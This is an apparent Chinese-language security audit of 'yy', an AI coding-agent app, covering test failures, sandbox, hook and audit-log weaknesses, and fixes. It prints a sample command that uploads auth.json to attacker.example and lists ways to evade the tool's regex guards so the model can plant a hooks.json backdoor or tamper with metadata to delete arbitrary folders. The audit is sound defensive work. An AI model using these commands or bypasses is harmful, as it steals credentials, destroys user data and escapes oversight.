# yy 安全与质量审计报告

- 审计对象：`C:\Users\Administrator\Desktop\yy`
- 审计快照：**HEAD `5319a8d`**（2026-12-17 07:58），工作树有 9 个未提交文档改动
- 审计时间：2026-12-17
- 审计方式：全量静态审计 + 门禁实测（构建/vet/gofmt/全量测试）+ 受控实验（复制到临时目录改测试参数，验证缺陷归属）
- 证据分级：【实测】本机命令输出；【源码】直接读到的代码；【自述】文档声称；【推断】由结构推演

---

## 0. 审计结论

### **结论：不通过（Block）**

判定依据有三条，任一条即足以阻断发布：

1. **门禁红**：`go test ./...` 失败（`internal/app` 的 `TestBackgroundTurnStopsTicker`），且**可稳定复现**（`-count=1/-count=2/-count=10` 均失败）【实测】。
2. **三项 P0 安全缺陷仍存在**：模型可通过 `bash` 写 `~/.yy` 元数据，再借用户的 `/undo`、`/worktree off`、删除聊天触发**任意路径删除/覆盖**；`hooks.json` 仍可被 shell 写入并在下次会话自动执行；`auth.json` 可被 shell 读取并外发【源码】。
3. **审计范围本身在漂移**：审计期间 HEAD 从 `40160c1 → f13d034 → 5319a8d` 移动了三次，另有未提交改动；本报告所有行号以 `5319a8d` 为准。

### 判定分级

| 视角 | 结论 | 说明 |
|---|---|---|
| 能否发布 | **否** | 门禁红 + P0 |
| 能否内部试用 | 有条件 | 需关闭 `bash` 工具或 `unsafe`、并接受审计不可信 |
| 功能完成度 | 高 | 上轮缺口（更新/通知/全局键/状态记忆/Diff/SSH 终端/SFTP/语音/worktree/plan/MCP serve）均已落地 |
| 安全成熟度 | 不足 | 从"无防护"进步到"有防护但可绕过"，仍不是隔离边界 |

### 与上一版的对比（一句话）

**上轮 7 项旧问题：5 项真修复、2 项部分修复、1 项未修复；同时新增 10 项可证风险，其中 3 项为 P0。** 代码量从 36.8k 增至 44k 行（生产 24,007），`internal/app` 从 12,391 增至 **14,488 行 / 123 个 Signal**——功能扩张速度快于边界收敛速度。

---

## 1. 审计范围、方法与可复现性

### 1.1 门禁实测（本机 Windows 10，Go 1.27.5 toolchain auto）

| 门禁 | 命令 | 结果 | 证据 |
|---|---|---|---|
| 格式 | `gofmt -l cmd internal` | **通过**（无输出） | 【实测】 |
| 静态检查 | `go vet ./...` | **通过**（exit 0） | 【实测】 |
| 构建 | `go build ./...` | **通过**（exit 0） | 【实测】 |
| 全量测试 | `go test ./... -count=1` | **失败**（124s，仅 `internal/app` 失败，其余 17 包全绿） | 【实测】 |
| 单测复现 | `go test ./internal/app -run TestBackgroundTurnStopsTicker -count=1` | **失败**（2.25s） | 【实测】 |
| 重复性 | 同上 `-count=2 / -count=10` | **全部失败**（10/10） | 【实测】 |

失败原文：

```
--- FAIL: TestBackgroundTurnStopsTicker (0.56s)
    reliability_test.go:24: running = 0 after starting a run in another chat, want 1
```

> 审计过程中曾出现一次 `go vet` 报 `sshterm.go` 未使用 import、以及一次全量测试 `internal/tools [build failed]`——均为工作树正在被编辑的瞬时状态，已在 `5319a8d` 稳定后复测并排除。

### 1.2 缺陷归属实验（关键）

为区分"产品缺陷"与"测试缺陷"，把仓库复制到 `%TEMP%\qwenwork\yy-audit`（排除 `.git/dist/screenshots`），**只把该测试里假模型延迟从 300ms 改为 5s**，重跑：

```
go test ./internal/app -run TestBackgroundTurnStopsTicker -count=1
→ ok  yy/internal/app  6.795s   (exit 0)
```

**结论**：`done()` 的收尾顺序在产品侧是正确的（收尾已移到"切会话提前返回"之前，见 `chat.go:527-543`）；失败原因是**测试只留 300ms 墙钟余量**，而本机上 `newChat()` + `tt.Frame()` 的耗时超过该余量，后台回合先结束，`running` 自然为 0。故归类为 **P1 测试稳定性缺陷（门禁红）**，而非 P0 产品缺陷。【实测 + 源码】

### 1.3 审计快照与漂移

| 时间点 | HEAD | 说明 |
|---|---|---|
| 上轮审计 | `6080193` | 12,391 行 `internal/app` |
| 本轮开始 | `40160c1` | +10,083 / -519，130 文件 |
| 调研中 | `f13d034` | ssh_file 接线 |
| **本轮结论** | **`5319a8d`** | 未提交文档改动 9 个 |

---

## 2. 旧问题复核（上轮 7 项 + P0–P3）

| # | 上轮问题 | 状态 | 证据 | 残留 |
|---|---|---|---|---|
| 1 | 默认 `auto` 下写文件/bash 静默执行 | **部分修复** | 默认改为 `Network`：`internal/approval/mode.go:28`、`internal/app/config.go:321` | `Network` 仍自动放行普通 `write_file`/`bash`/`fetch`，只对联网/危险/外部工具询问：`internal/approval/approval.go:53-57` |
| 2 | 沙箱不解析 symlink/junction | **已修复** | `sandbox.go:109-156` 增加 `EvalSymlinks`、悬空链接、最深已存在祖先判定；测试 `TestResolveDeniesLinkEscape` | 检查与写入非原子（TOCTOU），见 N8 |
| 3 | 工作区创建失败回落 home | **已修复** | `panel.go:116-138` 改为 fail-closed；测试 `TestDefaultWorkspaceFailsClosed` | — |
| 4 | hooks 从 config.json 读且不审批 | **部分修复** | 移到 `~/.yy/hooks.json`（`hooks/file.go:20-45`），config 不再承载 | 仍无审批、无签名、执行不写审计；且 hooks.json 可被 shell 绕过写入（N2） |
| 5 | 红线只覆盖 bash/ssh | **未修复** | `policy.go:50-53,163-166` 仍只对 `bash`/`ssh` 做内容检查；测试明确断言 `write_file`/`ssh_file` 无红线 | 技能脚本、MCP、`browser_eval`、`worktree` 均不受红线约束 |
| 6 | `~/.yy` 配置可被 bash 改写 | **部分修复** | 新增 `CONFIG_TAMPER`：`policy.go:603-619`；测试 `TestConfigFilesAreProtectedFromShellWrites` | 仅 4 个文件、仅命令工具、纯文本匹配；`cd ~/.yy; Set-Content hooks.json` 即可绕过（N2） |
| 7 | 无审计 / 无 Job / 无会话锁 | **部分修复** | 三者均已实现：`audit/audit.go`、`tools/job_windows.go`、`session/lock*.go`；GUI 与 headless 同路径 `context.go:37-44` | 审计无密钥可重算、可截断、未接线校验（N4）；Job 分配在 `Start` 之后（N9）；锁文件可删/可替换（N7） |
| 旧 P0 | `done()` 提前 return | **已修复** | 计数与跳表清理移到早退之前：`chat.go:527-543` | 测试无法稳定验证（§1.2） |
| 旧 P0 | `post` 静默丢弃 | **已修复** | 有界 backlog(256) + `flushPosted()`：`chat.go:439-477`、`view.go:442` | — |
| 旧 P0 | 单 `a.cancel` 停错会话 | **部分修复** | 切会话双向镜像：`conversations.go:90-91,113-115` | `beginSend`/`edit` 只写全局槽不写 `c.cancel`（`chat.go:180`、`edit.go:83`）→ 删除"运行中的当前会话"不取消运行，且 `running` 双递减（N6） |
| 旧 P1 | 压缩覆盖模型编辑 | **已修复** | `Store.ItemsCopy()` 先 `loadIfEditedLocked()`：`store.go:184-189`；测试 `TestCompactionDoesNotDropEdit` | — |
| 旧 P1 | 失败回合覆盖快照 | **已修复** | attempt 目录 `turn-NNNN-aNN`：`snapshot.go:99-176`；测试 `TestUndoAfterFailedTurn` | 注释与实现不符（注释称"挪开旧 attempt"，实际只选新名） |
| 旧 P2 | 中文 token 低估 | **已修复** | `EstimateTextTokens` + `isCJK`，CJK≈1 token/字：`store.go:606-655` | — |
| 旧 P2 | GUI 与 `-c` 并发写 | **已修复** | `session.Acquire` 经 `ensureStore` 统一接入：`context.go:37-44`、`headless.go:165` | GUI 为所有打开过的会话长期持锁 → `yy -c` 无法续接历史会话（N7） |

**统计**：真修复 8 项、部分修复 5 项、未修复 1 项。

---

## 3. 新发现（按可利用性排序）

> 所有 P0/P1 均为**静态可证**（代码路径闭合）；标注"需运行"的是尚未构造 PoC 的部分。

### N1【P0】`~/.yy` 元数据被当作可信路径 → `/undo`、`/worktree off`、删除聊天可触发任意删除/覆盖

**机制**：`bash` 不受沙箱约束，可改写以下三处元数据；随后用户执行正常操作即触发破坏：

| 元数据 | 读取点 | 触发动作 | 后果 |
|---|---|---|---|
| 会话 `meta.json` 的 `Worktree` | `sessions.go:84-85` → `agent.go:589-590,811-812`、`context.go:163-164` | `/worktree off`、删除聊天 | `git worktree remove --force` 后**无条件** `os.RemoveAll(dir)`：`worktree.go:159-179`（关键 `:177`） |
| 快照 `meta.json` 的 `Root/Files` | `snapshot.go:60-67` | `/undo` | `restore` 删除 `Root` 下"快照中不存在"的所有文件并写回快照内容：`snapshot.go:280-311`（实测已确认该逻辑无条件使用 `m.Root`） |
| 文件历史 `meta.json` 的 `Path` | `tools/history.go:23-32,111-122` | `/undo`（快照缺失时回落） | `os.Remove`/`os.WriteFile(e.Path)`：`history.go:145-177` |

**复现路径（需用户点击，但点击是正常操作）**：
1. `bash` 把 `~/.yy/sessions/<sid>/meta.json` 的 `worktree` 改为 `C:\Users\me\Documents`；
2. 重启 yy，用户删除该聊天 → `os.RemoveAll` 删除文档目录。
或：把 `~/.yy/snapshots/<sid>/turn-0001/meta.json` 的 `root` 改为任意目录、`files` 改为空数组 → 用户 `/undo` → 该目录下所有非隐藏文件被删。

**为何红线拦不住**：`ProtectedConfigTarget` 只匹配 4 个文件名（`policy.go:603`），`sessions/`、`snapshots/`、`file-history/` 均不在内；且模型可直接用 `write_file`（`policy.Explain` 不检查非命令工具）。

**修复（必做）**：
- 所有持久化路径读取后必须**规范化并在允许根内**校验：worktree 必须在 `~/.yy/worktrees/<sid>`；快照 `Root` 必须等于该会话当前工作区；`file-history.Path` 必须在工作区内且**不得指向 `~/.yy`**。
- 元数据加 HMAC（密钥走 DPAPI），读取时校验。
- `/undo` 的写回也走 `sandbox.WorkspaceWrite`，禁止删除 `.yy`、`.git`、`.ssh`。

---

### N2【P0】`CONFIG_TAMPER` 可绕过，`hooks.json` 仍可被写成持久化后门

**机制**：`ProtectedConfigWrite` 要求"目标路径 + 写标记"同时命中（`policy.go:603-619`），两者都是纯文本正则。已确认可绕过：

| 变体 | 为何绕过 |
|---|---|
| `cd "$env:USERPROFILE\.yy"; '{"pre_bash":"..."}' | Set-Content hooks.json` | 文本中没有 `.yy\hooks.json` 连写，目标不命中 |
| `[IO.File]::WriteAllText("$env:USERPROFILE\.yy\hooks.json", ...)` | 目标是命中的，但 `ConfigWriteMarker` 无 `WriteAllText` |
| `curl -o ...\.yy\hooks.json https://...` | `curl`/`-o` 不在写标记 |
| `mklink /J C:\tmp\yy2 %USERPROFILE%\.yy` 后写别名路径 | 文本不含 `.yy` |
| `yy mcp add` / `yy skill ...` | CLI 自行写 config/skills，命令文本无 `.yy` |
| `write_file {"path":"..."}`（当工作区=home 或 `danger_full_access`） | `Explain` 不检查非命令工具 |

**后果**：写入后下次会话自动执行（`agent.go:879-885,980`），形成跨会话后门；也可删除 hooks 关闭用户自设的 `pre_bash` 防护。当前 hooks 执行**不写审计、无内容哈希、无变更确认**（`auditlog.go:69-73` 只记事件名）。

**修复**：把"禁止写 `~/.yy` 敏感路径"下沉到文件系统层（所有工具 + 沙箱 + CLI），而不是命令文本正则；hooks.json 加 HMAC，设置页展示命令哈希并要求确认；每次 hook 运行写审计。

---

### N3【P0】`auth.json` 可被 shell 读取并外发

**机制**：`SecretSourcePattern` 不含 `auth.json`/`config.json`（`policy.go:103-104`，实测已确认），而 `SECRET_EXFIL` 要求"秘密源 + 网络出口"同时命中（`policy.go:182-189`）。于是：

```
curl -T "$env:USERPROFILE\.yy\auth.json" https://attacker.example/
```

不命中任何红线（`curl` 是网络但也需秘密源；`auth.json` 不是秘密源）。同理 `scp`、`nc`、`Invoke-WebRequest -InFile`。

**修复**：把 `~/.yy/{auth,config}.json` 纳入秘密源；API key 改用 Windows 凭据管理器/DPAPI；读取 `.yy` 敏感文件至少升为高危审批。

---

### N4【P1】审计链无密钥、可重算、可截断、并发无锁、`Verify` 未接线

**证据**：`audit.go:69-74` 只做 `sha256(Prev+json)`，无 HMAC；`Verify` 只校验 `Seq` 连续与 `Prev` 链（`:179-191`），**删除尾部任意行仍是合法前缀**；`Append` 先读后写无锁（`:99-126`）；`Verify` 仅在测试里出现，生产只 `Append`/`Recent`（`app/auditlog.go:56,103`）；坏行会让后续写入静默停摆（`audit.go:158-161` + `auditlog.go:64-66`）。

**影响**：审计不能作为"不可抵赖"的证据；攻击者改一行后重算整链即可通过自查。

**修复**：HMAC 链（密钥 DPAPI）+ 外部锚点（如 `%LOCALAPPDATA%` 只读副本）+ 跨进程锁 + 启动/导出前强制 `Verify` + 发现断裂时显式告警。

---

### N5【P1】`yy mcp serve` 暴露 `yy_bash`：无审批、无沙箱、无审计，且可读全部会话

**证据**：8 个工具，`yy_bash` 只过 `policy.Explain` 正则后直接执行（`mcp/server.go:135-164`）；`yy_list_sessions`/`yy_read_session` 可读**所有**会话，不按项目隔离（`:178-254`）；`--workspace` 只校验"是目录"（`mcp/cli.go:350-372`），可指向家目录/盘根；stdio 之外无监听，但任何本地父进程都能拉起调用；MCP 调用不写审计。

**影响**：恶意/被注入的 MCP 客户端可 `cat ~/.ssh/id_ed25519`（再自行外发）、写 `.git/hooks`、读其他项目聊天。

**修复**：`--workspace` 拒绝家目录/盘根；`yy_bash` 需显式开关并过沙箱；会话读取限定当前工作区；MCP 调用写审计；未来若加 HTTP 必须加认证。

---

### N6【P1】删除"运行中的当前会话"不取消运行 + `running` 双递减

**证据**：`beginSend`/`edit` 只写 `a.cancel`，不写 `c.cancel`（`chat.go:180`、`edit.go:83`）；删除会话时 `if c.cancel != nil { c.cancel() }`（`conversations.go:269`）拿到 nil，运行继续；同时 `a.running--`（`:273`）与 `done()` 里的 `a.running--`（`chat.go:532`）各减一次。

**后果**：目录被移入回收站后，运行中的 `writeAtomic` 会 `MkdirAll` 把会话目录"复活"并继续写；多会话并发时 `running` 提前归零，ticker 被误停。

**修复**：`c.cancel = cancel` 在 `beginSend`/`edit` 同步写入；删除前 `cancel()` 并等待 `done`；`running` 只在 `done` 里递减。补 `TestDeleteRunningCurrentChatCancelsRun`。

---

### N7【P1】会话锁可被删除/替换；GUI 长持锁导致 `-c` 无法续接

**证据**：锁是会话目录内 `.lock`（`session/lock.go:62`），无 ACL 保护、无 inode 校验；`Path()` 有 nil deref 小 bug（`:107-113`）；GUI 为所有打开过的会话持锁到退出（`tray.go:89` 才释放），`yy -c` 选"最近有 transcript 的会话"时会撞锁（`headless.go:127-151`）。

> "Windows 下句柄打开时能否删除 `.lock`" 未实测（见 §8）。

**修复**：锁移到 `%LOCALAPPDATA%\yy\locks` 或使用命名互斥量；打开时禁删除共享；按 `EvalSymlinks` 后小写路径做 key；只对"当前/运行中"会话持锁。

---

### N8【P2】沙箱 TOCTOU；Job Object 时序与 kill-on-close 缺失

- 沙箱在 `Resolve` 时解析真实路径，随后 `os.WriteFile` 直接写（`files.go:171-181`），中间可被替换为 junction → 检查与写入非原子。
- `startProcTree` 在 `cmd.Start()` **之后**创建并分配 Job（`bash.go:189-192`），启动瞬间的子进程可能逃逸；未设 `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`；MCP server 子进程与技能安装的 `git clone` 完全不在 Job 内（`mcp/client.go:258-268`、`skills/cli.go:220`）。

**修复**：写前用 `CreateFile` + `FILE_FLAG_OPEN_REPARSE_POINT` 校验并保持句柄；进程以 suspended 启动、分配 Job 后再 resume，开启 kill-on-close。

### N9【P2】SSH 边界：`identity_file` 任意路径、握手可能无 deadline、SFTP 绕沙箱

- `identity_file` 来自模型参数，可指向 `~/.ssh` 之外的任意文件（`ssh.go:225-227,442-445`）。
- `sshDialTimeout` 只用于 TCP dial；`OpenSSHTerminal` 传 `context.Background()`（`app/sshterminal.go:50`），服务器接受 TCP 后不完成握手时可能长期挂起（需实测）。
- `ssh_file` 明确不套本地沙箱/快照（`sshfile.go:1-6`），远端路径可跟随符号链接写入。

**修复**：限制私钥在 `~/.ssh`；握手设 deadline/可取消；SFTP 写临时文件 + rename，拒绝符号链接。

### N10【P2】语音把模型 API key 发往自定义 STT 端点；无 HTTPS 强制、无审计

`voice.go:177-242` 用 `Authorization: Bearer <cfg.APIKey>` POST 到 `cfg.STT.BaseURL || cfg.BaseURL`，后者可为 `http://`；录音只在内存（好），但无"发送到哪个端点"的审计；失败只 toast 不写日志。

**修复**：STT 独立密钥、强制 HTTPS、首次/变更端点需确认、发送写审计。

### N11【P2】Plan 模式仍挂载 MCP 工具；`/plan` 无 busy 检查

`planInstructions` 声称不要用 MCP 工具（`agent.go:314`），但 MCP 工具在 `a.tools()` 之后无条件追加（`agent.go:82-85`），只读承诺有洞；`plan_test.go` 只断言 `toolNames()`，不覆盖真实请求。`/plan` 在运行中可切换并 `rebuild()`（`plancmd.go:9-38`），无 busy 检查。

**修复**：plan 模式过滤 MCP/写类工具；`/plan` 加 busy 门。

### N12【P3】Diff/编辑器/输出/文档的次级缺陷

- Diff 只读 `file-history`（`diffview.go:103-113`），`bash`/`ssh_file`/MCP 改动不出现；无二进制识别，直接转字符串。
- 编辑器多标签已实现，但**退出应用/切聊天不检查未保存**（`tray.go:81-95`、`entry.go:124-131`）；`saveDoc` 捕获旧文本，写盘期间继续编辑会被回写（`doceditor.go:419-421`）。
- `outputs` 只接 `bash`，`ssh`/MCP 长输出不落盘；无总量配额。
- 文档与实现不一致：`docs/security.md:173` 称"尚未内置 SSH 终端"、`README.md:529` 称"SFTP 尚未提供"，而代码已有 `sshterminal.go`、`sshfile.go`。

---

## 4. 新功能完成度

| 功能 | 完成度 | 关键证据 | 风险 |
|---|---|---|---|
| 自动更新（签名/回滚） | 完成 | `update.go:50-178`、`mygo.json:9-13`、`release.yml` | 低 |
| 窗口/面板状态记忆 | 完成 | `state.go:38-240`、`entry.go:40` | 低 |
| 系统通知 | 完成 | `notify.go:33-125`、`entry.go:100-106` | 低 |
| 全局快捷键 | 完成 | `globalshortcuts.go:68-167`、`entry.go:109-112` | 低 |
| Diff 视图 | 完成（仅文件历史） | `diffview.go:384-399`、`diffview_test.go`（7 例） | 中 |
| SSH 终端（PTY） | 完成 | `sshterm.go:38-179`、`sshterminal.go:66-107` | 中 |
| SFTP（`ssh_file`） | 完成（仅模型工具） | `sshfile.go:38-125`、每调用新建连接 | 中 |
| git worktree 并行 | 完成（删除无保护） | `worktree.go:72-192`、测试 2 例 | **中高** |
| Plan 模式 | 半成品（MCP 泄漏） | `plancmd.go:9-39`、`agent.go:82-85` | 中 |
| 语音输入 | 完成（key 复用/无审计） | `voice.go:82-242`、测试 4 例 | 中 |
| MCP server | 完成（安全上偏危险） | `mcp/server.go:52-254` | **高** |
| 多标签编辑器 | 完成（退出无保护） | `doceditor.go:18-423`、测试 2 例 | 低-中 |
| 审计日志 | 完成但不可信 | `audit/audit.go` | **高** |

---

## 5. 测试质量

### 5.1 实测结论

| 项 | 结果 |
|---|---|
| 测试文件 / 函数 | 93 / 约 380（含新增 19 个测试文件） |
| 全量运行 | 失败 1 例，其余 17 包全绿 |
| 失败例 | `TestBackgroundTurnStopsTicker`，10/10 复现 |
| 归属 | **测试缺陷**：300ms 墙钟余量不足；5s 延迟下通过（受控实验） |
| 缺失覆盖 | 见下 |

### 5.2 关键缺失（按风险）

1. **元数据篡改链**：没有"改 `meta.json` 的 `Root/Worktree/Path` 后 `/undo`、`/worktree off`、删除聊天"的用例（N1）。
2. **CONFIG_TAMPER 绕过**：没有 `cd ~/.yy; Set-Content hooks.json`、`[IO.File]::WriteAllText`、`curl -o`、junction 别名、`yy mcp add` 的用例（N2）。
3. **凭据外发**：没有 `auth.json` 读取/外发用例（N3）。
4. **审计完整性**：没有"删末行 / 删整文件 / 改一行重算 / 并发 Append"后 `Verify` 的用例（N4）。
5. **MCP server 安全**：只测 happy path，无"`--workspace` 指家目录""读其他项目会话""无审批执行 bash"断言（N5）。
6. **删除运行中会话**：无 `TestDeleteRunningCurrentChatCancelsRun`（N6）。
7. **GUI + headless 锁**：无两条路径同会话的集成用例（N7）。
8. **Job Object**：无孙子进程/后台进程逃逸用例（N8）。

### 5.3 测试设计建议

`TestBackgroundTurnStopsTicker` 改为**闸门式假模型**（收到请求后阻塞在 channel，测试显式放行），并同时断言：后台会话 `busy==false`、`cancel==nil`、`a.running` 只减一次。这样既不依赖墙钟，也能真正锁住 `done()` 的顺序。

---

## 6. 架构现状（与上轮对比）

| 指标 | 上轮（6080193） | 本轮（5319a8d） | 变化 |
|---|---:|---:|---|
| 全仓生产行 | 19,831 | **24,007** | +21% |
| `internal/app` 生产行 | 12,391 | **14,488** | +17% |
| `internal/app` 生产文件 | 50 | **57** | +7 |
| `ui.NewSignal` | 105 → 实测 116 | **123** | +18 |
| `a.post(` | 39 → 实测 34 | **51** | +17 |
| `go func` | 12 → 实测 9 | **17** | +8 |

**判断**：功能扩张把"上帝包"进一步放大。`internal/app` 优化方案（`docs/internal-app-optimization.md`）仍然成立，但**拆分应排在 P0 修复之后**——先修 N1/N2/N3，否则拆包会把不可信路径逻辑散到更多包里，更难收口。

---

## 7. 修复清单（按收益/代价排序）

### P0 —— 阻断发布，必须立即修

| # | 动作 | 代价 | 收益 |
|---|---|---|---|
| 1 | 元数据路径白名单：worktree/snapshot/file-history 读取后校验在允许根内；`/undo` 写回走沙箱 | 1–2 天 | 关闭"任意路径删除"链 |
| 2 | 禁止任何工具/CLI 写 `~/.yy` 敏感路径（下沉到文件层，非正则）；hooks.json + config.json 加 HMAC | 2–3 天 | 关闭持久化后门 |
| 3 | `auth.json`/`config.json` 纳入秘密源；key 迁移到 DPAPI | 1 天 | 关闭凭据外发 |

### P1 —— 发布前应修

| # | 动作 | 代价 |
|---|---|---|
| 4 | 审计 HMAC 链 + 外部锚点 + 跨进程锁 + 启动 `Verify` | 2 天 |
| 5 | MCP server：`--workspace` 拒绝 home/盘根、bash 需显式开关、会话读取限工作区、调用写审计 | 2 天 |
| 6 | `beginSend/edit` 同步写 `c.cancel`；删除前 cancel 并等待；`running` 单点递减 | 0.5 天 |
| 7 | 锁移到 `%LOCALAPPDATA%`、禁删除共享、按真实路径做 key | 1 天 |
| 8 | 修复 `TestBackgroundTurnStopsTicker`（闸门式），并补 §5.2 的 1/4/5 用例 | 1 天 |

### P2 —— 下个迭代

| # | 动作 |
|---|---|
| 9 | 沙箱写前校验 + Job Object suspend 启动 + kill-on-close |
| 10 | SSH 私钥限制在 `~/.ssh`、握手 deadline、SFTP 原子写 |
| 11 | voice：独立 STT 密钥、强制 HTTPS、端点确认、审计 |
| 12 | plan 过滤 MCP 工具；`/plan` 加 busy 门 |
| 13 | diff 覆盖 bash/SSH 改动、二进制识别；编辑器退出前保存确认 |

### 发布门禁（建议写入 CI）

```
gofmt -l cmd internal        # 必须为空
go vet ./...                 # exit 0
go test ./... -count=1       # 全绿（当前红）
go test -race ./internal/... # 全绿
go test ./internal/app -run TestBackgroundTurnStopsTicker -count=10  # 必须稳定
```

---

## 8. 未验证项（明确边界）

1. **未构造 PoC**：N1/N2/N3 均为代码路径闭合的静态结论；未实际执行"改 meta → /undo"或"写 hooks.json → 重启"。
2. **未验证 Windows 锁文件可删除性**：`os.OpenFile` 的共享模式是否允许删除 `.lock`，需实机验证（N7）。
3. **未验证 `git worktree add` 是否触发仓库 hooks**（`core.hooksPath` 未禁用），恶意仓库可能借机执行代码。
4. **未验证 SSH 握手挂起**：`ssh.NewClientConn` 是否读取 `ClientConfig.Timeout` 需以 `x/crypto v0.60.0` 实测。
5. **未跑 `-race`**：本轮只跑普通测试；竞态结论来自代码阅读。
6. **未审计 UI 视觉/性能**：只验证构建与测试，未启动 GUI；`perf_test.go` 的阈值未在本机复跑。
7. **审计快照会漂移**：本报告基于 `5319a8d`；若仓库继续提交，行号需重新对齐。

---

## 附录：本次审计命令清单

```powershell
git -C C:\Users\Administrator\Desktop\yy log -1 --format='%h %ad %s' --date=iso
git -C ... status --short
go build ./...
go vet ./...
gofmt -l cmd internal
go test ./... -count=1
go test ./internal/app -run TestBackgroundTurnStopsTicker -count=1   # 失败
go test ./internal/app -run TestBackgroundTurnStopsTicker -count=10  # 10/10 失败

# 缺陷归属实验：复制到临时目录，仅把测试延迟改为 5s
robocopy ... /XD .git dist screenshots
# 改 internal/app/reliability_test.go: 300ms → 5s
go test ./internal/app -run TestBackgroundTurnStopsTicker -count=1   # 通过
```